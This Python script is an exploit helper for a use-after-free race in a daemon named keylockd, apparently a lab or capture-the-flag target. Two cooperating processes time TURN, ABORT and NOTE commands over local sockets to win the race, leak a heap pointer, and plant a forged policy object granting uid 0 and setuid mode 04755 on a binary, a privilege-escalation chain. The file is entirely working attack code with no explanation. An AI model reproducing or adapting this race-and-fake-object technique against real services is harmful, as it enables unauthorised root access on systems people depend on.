#!/usr/bin/env python3
"""Remote helper for keylockd BOTH-gap UAF race. Runs on target as engineer-red or engineer-blue.

Protocol: red and blue processes coordinate through /tmp/klrace files using the
host CLOCK_MONOTONIC (same clock as keylockd). Red fires TURN at T0; blue fires
TURN at T0+2ms; ABORT/NOTE control actions fire at T0+4ms.
"""
import base64
import json
import os
import re
import select
import socket
import sys
import time

RUNDIR = "/tmp/klrace"
PORT = {"red": 9400, "blue": 9401}
CLOCK = time.CLOCK_MONOTONIC

T_BLUE_OFF_NS = 2_000_000
T_ABORT_OFF_NS = 4_000_000
T_LEAD_NS = 120_000_000


def mono():
    return time.clock_gettime_ns(CLOCK)


def wait_until(target_ns):
    while True:
        d = target_ns - mono()
        if d <= 0:
            return
        if d > 2_000_000:
            time.sleep((d - 2_000_000) / 1e9)


def atomic_write(path, data):
    if isinstance(data, str):
        data = data.encode()
    tmp = "%s.tmp.%d" % (path, os.getpid())
    with open(tmp, "wb") as f:
        f.write(data)
        f.flush()
        os.fsync(f.fileno())
    os.replace(tmp, path)


def wait_file(path, timeout=5.0):
    end = time.time() + timeout
    while time.time() < end:
        try:
            with open(path, "rb") as f:
                return f.read()
        except FileNotFoundError:
            time.sleep(0.0005)
    return None


class Snapshot:
    def __init__(self, sock):
        self.s = sock
        self.port = None

    def close(self):
        try:
            self.s.close()
        except Exception:
            pass


def connect_slot(role):
    port = PORT[role]
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    s.settimeout(2.0)
    s.connect(("127.0.0.1", port))
    # drain banner
    s.setblocking(False)
    data = b""
    start = time.time()
    last = start
    while True:
        now = time.time()
        if data and now - last > 0.03:
            break
        if now - start > 1.0:
            break
        r, _, _ = select.select([s], [], [], 0.01)
        if r:
            try:
                d = s.recv(4096)
            except BlockingIOError:
                continue
            if not d:
                break
            data += d
            last = time.time()
    if b"ERR this is the" in data or b"ERR too many" in data:
        raise RuntimeError("slot rejected: %r" % data[:200])
    if not data:
        raise RuntimeError("no banner on port %d" % port)
    return Snapshot(s)


def read_reply(sock, total=1.5, idle=0.08):
    s = getattr(sock, "s", sock)
    data = b""
    start = time.time()
    last = start
    while True:
        now = time.time()
        if data and now - last >= idle:
            break
        if now - start >= total:
            break
        r, _, _ = select.select([s], [], [], 0.02)
        if r:
            try:
                d = s.recv(65536)
            except BlockingIOError:
                continue
            if not d:
                break
            data += d
            last = time.time()
    return data


def b64(data):
    return base64.b64encode(data).decode()


def parse_octal_mode(reply):
    m = re.search(rb"\(mode ([0-7]+)\)", reply)
    if not m:
        return None
    return int(m.group(1), 8)


def coordinate(role):
    if role == "blue":
        atomic_write(os.path.join(RUNDIR, "blue_ready"), b"1")
        raw = wait_file(os.path.join(RUNDIR, "t0"), 5.0)
        if raw is None:
            raise RuntimeError("blue timed out waiting for t0")
        return int(raw.strip())
    else:
        raw = wait_file(os.path.join(RUNDIR, "blue_ready"), 5.0)
        if raw is None:
            raise RuntimeError("red timed out waiting for blue_ready")
        t0 = mono() + T_LEAD_NS
        atomic_write(os.path.join(RUNDIR, "t0"), str(t0))
        return t0


def emit(obj):
    sys.stdout.write(json.dumps(obj) + "\n")
    sys.stdout.flush()


def stage_both(role):
    turn = connect_slot(role)
    t0 = coordinate(role)
    try:
        if role == "red":
            wait_until(t0)
            turn.s.sendall(b"TURN\n")
            rep_turn = read_reply(turn.s)
            out = {"role": "red", "stage": "both", "turn_b64": b64(rep_turn)}
        else:
            wait_until(t0 + T_BLUE_OFF_NS)
            turn.s.sendall(b"TURN\n")
            rep_turn = read_reply(turn.s)
            out = {"role": "blue", "stage": "both", "turn_b64": b64(rep_turn)}
            atomic_write(os.path.join(RUNDIR, "blue_result.json"), json.dumps(out))
        emit(out)
    finally:
        turn.close()


def stage_leak(role, payload_hex):
    turn = connect_slot(role)
    ctrl = connect_slot(role) if role == "red" else None
    t0 = coordinate(role)
    try:
        if role == "red":
            wait_until(t0)
            turn.s.sendall(b"TURN\n")
            wait_until(t0 + T_ABORT_OFF_NS)
            ctrl.s.sendall(b"ABORT\nNOTE " + payload_hex.encode() + b"\n")
            rep_turn = read_reply(turn.s)
            rep_ctrl = read_reply(ctrl.s)
            out = {
                "role": "red",
                "stage": "leak",
                "turn_b64": b64(rep_turn),
                "ctrl_b64": b64(rep_ctrl),
            }
        else:
            wait_until(t0 + T_BLUE_OFF_NS)
            turn.s.sendall(b"TURN\n")
            rep_turn = read_reply(turn.s)
            out = {"role": "blue", "stage": "leak", "turn_b64": b64(rep_turn)}
            atomic_write(os.path.join(RUNDIR, "blue_result.json"), json.dumps(out))
        emit(out)
    finally:
        turn.close()
        if ctrl is not None:
            ctrl.close()


def build_fake_policy(base):
    import struct

    p = bytearray(32)
    p[0:8] = struct.pack("<Q", base + 0x4160)      # name -> "standard"
    p[8:12] = struct.pack("<I", 0)                 # uid 0
    p[12:16] = struct.pack("<I", 0)                # gid 0
    p[16:20] = struct.pack("<I", 0x9ED)            # mode 04755 (includes 0x800 setuid + summit bit)
    p[20:24] = struct.pack("<I", 0)
    p[24:32] = struct.pack("<Q", base + 0x4169)    # path -> "/usr/local/bin/beacon-release"
    return bytes(p)


def stage_heap(role, payload_hex, base_hex, base_low32_hex):
    turn = connect_slot(role)
    ctrl = connect_slot(role) if role == "red" else None
    t0 = coordinate(role)
    try:
        if role == "red":
            base = int(base_hex, 16)
            base_low32 = int(base_low32_hex, 16)
            wait_until(t0)
            turn.s.sendall(b"TURN\n")
            wait_until(t0 + T_ABORT_OFF_NS)
            ctrl.s.sendall(b"ABORT\nNOTE " + payload_hex.encode() + b"\n")
            rep_turn = read_reply(turn.s)
            rep_ctrl = read_reply(ctrl.s)
            raw = wait_file(os.path.join(RUNDIR, "blue_result.json"), 2.5)
            if raw is None:
                out = {"role": "red", "stage": "heap", "ok": False,
                       "why": "no blue_result", "turn_b64": b64(rep_turn),
                       "ctrl_b64": b64(rep_ctrl)}
                emit(out)
                return
            blue_res = json.loads(raw.decode())
            rep_blue = base64.b64decode(blue_res["turn_b64"])
            blue_mode = parse_octal_mode(rep_blue)
            standard_ok = (b"release policy 'standard' applied to /usr/local/bin/beacon-release (mode 0755)" in rep_turn)
            if not standard_ok or blue_mode is None:
                out = {"role": "red", "stage": "heap", "ok": False,
                       "why": "race failed", "turn_b64": b64(rep_turn),
                       "ctrl_b64": b64(rep_ctrl), "blue_b64": blue_res["turn_b64"],
                       "blue_mode": blue_mode}
                emit(out)
                return
            r_low32 = blue_mode & 0xFFFFFFFF
            base_high32 = base >> 32
            if r_low32 > base_low32:
                r_high32 = base_high32
            else:
                r_high32 = base_high32 + 1
            r_full = (r_high32 << 32) | r_low32
            delta = r_full - base
            sane = ((r_full & 0xF) == 0 and 0 < delta < 0x80000000 and
                    ((r_full + 0x7F) & 0xF) >= 0x8)
            if not sane:
                out = {"role": "red", "stage": "heap", "ok": False,
                       "why": "implausible heap ptr", "r_low32_hex": hex(r_low32),
                       "r_full_hex": hex(r_full), "delta_hex": hex(delta),
                       "blue_mode": blue_mode, "turn_b64": b64(rep_turn),
                       "blue_b64": blue_res["turn_b64"]}
                emit(out)
                return
            time.sleep(0.06)
            fake = build_fake_policy(base)
            turn.s.sendall(b"NOTE " + fake.hex().encode() + b"\n")
            note_rep = read_reply(turn.s, total=1.0, idle=0.05)
            out = {"role": "red", "stage": "heap", "ok": True,
                   "r_low32_hex": hex(r_low32), "r_full_hex": hex(r_full),
                   "delta_hex": hex(delta), "blue_mode": blue_mode,
                   "turn_b64": b64(rep_turn), "ctrl_b64": b64(rep_ctrl),
                   "blue_b64": blue_res["turn_b64"], "note_b64": b64(note_rep),
                   "fake_hex": fake.hex()}
            emit(out)
        else:
            wait_until(t0 + T_BLUE_OFF_NS)
            turn.s.sendall(b"TURN\n")
            rep_turn = read_reply(turn.s)
            out = {"role": "blue", "stage": "heap", "turn_b64": b64(rep_turn)}
            atomic_write(os.path.join(RUNDIR, "blue_result.json"), json.dumps(out))
            emit(out)
    finally:
        turn.close()
        if ctrl is not None:
            ctrl.close()


def stage_final(role, payload_hex=None):
    turn = connect_slot(role)
    ctrl = connect_slot(role)
    t0 = coordinate(role)
    try:
        if role == "red":
            wait_until(t0)
            turn.s.sendall(b"TURN\n")
            wait_until(t0 + T_ABORT_OFF_NS)
            ctrl.s.sendall(b"ABORT\n")
            rep_turn = read_reply(turn.s)
            rep_ctrl = read_reply(ctrl.s)
            out = {"role": "red", "stage": "final",
                   "turn_b64": b64(rep_turn), "ctrl_b64": b64(rep_ctrl)}
            emit(out)
        else:
            wait_until(t0 + T_BLUE_OFF_NS)
            turn.s.sendall(b"TURN\n")
            wait_until(t0 + T_ABORT_OFF_NS)
            ctrl.s.sendall(b"ABORT\nNOTE " + (payload_hex or "").encode() + b"\n")
            rep_turn = read_reply(turn.s)
            rep_ctrl = read_reply(ctrl.s)
            out = {"role": "blue", "stage": "final",
                   "turn_b64": b64(rep_turn), "ctrl_b64": b64(rep_ctrl)}
            atomic_write(os.path.join(RUNDIR, "blue_result.json"), json.dumps(out))
            emit(out)
    finally:
        turn.close()
        ctrl.close()


def main():
    if len(sys.argv) < 3:
        raise SystemExit("usage: klrace_helper.py role stage [args]")
    role = sys.argv[1]
    stage = sys.argv[2]
    if stage == "both":
        stage_both(role)
    elif stage == "leak":
        payload = sys.argv[3] if role == "red" else ""
        stage_leak(role, payload)
    elif stage == "heap":
        if role == "red":
            stage_heap(role, sys.argv[3], sys.argv[4], sys.argv[5])
        else:
            stage_heap(role, "", "0", "0")
    elif stage == "final":
        payload = sys.argv[3] if role == "blue" else None
        stage_final(role, payload)
    else:
        raise SystemExit("unknown stage %s" % stage)


if __name__ == "__main__":
    main()
